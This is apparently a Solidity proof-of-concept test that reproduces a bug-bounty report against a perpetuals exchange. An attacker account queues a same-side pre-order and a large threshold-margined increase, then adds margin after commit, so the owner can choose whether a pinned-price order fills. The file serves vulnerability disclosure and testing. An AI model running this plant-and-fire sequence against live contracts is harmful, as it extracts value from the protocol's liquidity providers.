// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

// Authored local reduction of Immunefi report #98854. The submission forks the deployed Arbitrum Sepolia release
// and replays three real keeper transactions, so it cannot be replayed offline against a source patch. This test
// reproduces the same plant-and-fire sequence on the snapshot source through the in-tree BasePerpTest fixture with
// the submission's sizes and margins. See README.md.
import {FindingBase} from "./FindingBase.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";

contract PocTest is FindingBase {
    uint256 internal constant FUND = 60_000e6;
    uint256 internal constant BASE_NOTIONAL = 10_000e6;
    uint256 internal constant BASE_MARGIN = 3_000e6;
    uint256 internal constant PRE_NOTIONAL = 100_000e6;
    uint256 internal constant PRE_BUFFER = 50e6;
    uint256 internal constant ARM_NOTIONAL = 4_000_000e6;
    uint256 internal constant ARM_DELTA = 1e6;
    uint256 internal constant RESCUE = 5_000e6;

    function test_commit_screen_ignores_queued_same_side_increases_addMargin_rescue_decides_pinned_increase_after_commit() public {
        _warpTo(WEEK_MON_10UTC);
        _fundJunior(LP_J, 50_000_000e6);
        _fundTrader(ATTACKER, FUND);
        _refreshMark(PX);

        // Base position, then the plant: a same-side pre-order queued ahead of an increase ("arm") that is margined
        // to the commit-screen threshold. The commit screen prices the arm against the live position only.
        _openNow(ATTACKER, CfdTypes.Side.LONG, _sizeFor(BASE_NOTIONAL, PX), BASE_MARGIN, PX);
        _refreshMark(PX);
        uint256 preSize = _sizeFor(PRE_NOTIONAL, PX);
        uint64 preId =
            _commitOpen(ATTACKER, CfdTypes.Side.LONG, preSize, _minMargin(CfdTypes.Side.LONG, preSize) + PRE_BUFFER);
        uint256 armSize = _sizeFor(ARM_NOTIONAL, PX);
        uint256 armThreshold = _minMargin(CfdTypes.Side.LONG, armSize);
        uint64 armId = _commitOpen(ATTACKER, CfdTypes.Side.LONG, armSize, armThreshold + ARM_DELTA);
        _advance(2);

        uint256 snap = vm.snapshotState();

        // DECLINE branch: the owner does nothing. The pre-order fills, the arm fails terminally and is refunded.
        assertTrue(_executed(_exec(preId, PX)), "pre-order fills");
        OrderV3Types.ExecutionResult memory declined = _exec(armId, PX);
        assertFalse(_executed(declined), "without the rescue the admitted arm does not fill");
        uint256 sizeDeclined = _sizeOf(ATTACKER);
        vm.revertToState(snap);

        // EXERCISE branch: same orders, same pinned price. After the commit the owner adds margin between the
        // pre-order and the arm, and the arm fills.
        assertTrue(_executed(_exec(preId, PX)), "pre-order fills");
        vm.prank(ATTACKER);
        engine.addMargin(ATTACKER, RESCUE);
        OrderV3Types.ExecutionResult memory exercised = _exec(armId, PX);
        assertTrue(_executed(exercised), "BUG: a post-commit addMargin decides whether the pinned arm fills");
        assertEq(_sizeOf(ATTACKER), sizeDeclined + armSize, "the 4,000,000 USDG arm is live only when the owner chose");
    }

    /// @dev Smallest marginDelta (0.01 USDG steps) the lens previews as OK at PX: the commit-time screen.
    function _minMargin(CfdTypes.Side side, uint256 size) internal view returns (uint256 hi) {
        hi = clearinghouse.getFreeBuyingPowerAssets(ATTACKER);
        require(engineLens.previewOpenRevertCode(ATTACKER, side, size, hi, PX) == 0, "no margin passes the commit preview");
        if (engineLens.previewOpenRevertCode(ATTACKER, side, size, 0, PX) == 0) return 0;
        uint256 lo;
        while (hi - lo > 1e4) {
            uint256 mid = (lo + hi) / 2;
            if (engineLens.previewOpenRevertCode(ATTACKER, side, size, mid, PX) == 0) hi = mid;
            else lo = mid;
        }
    }
}
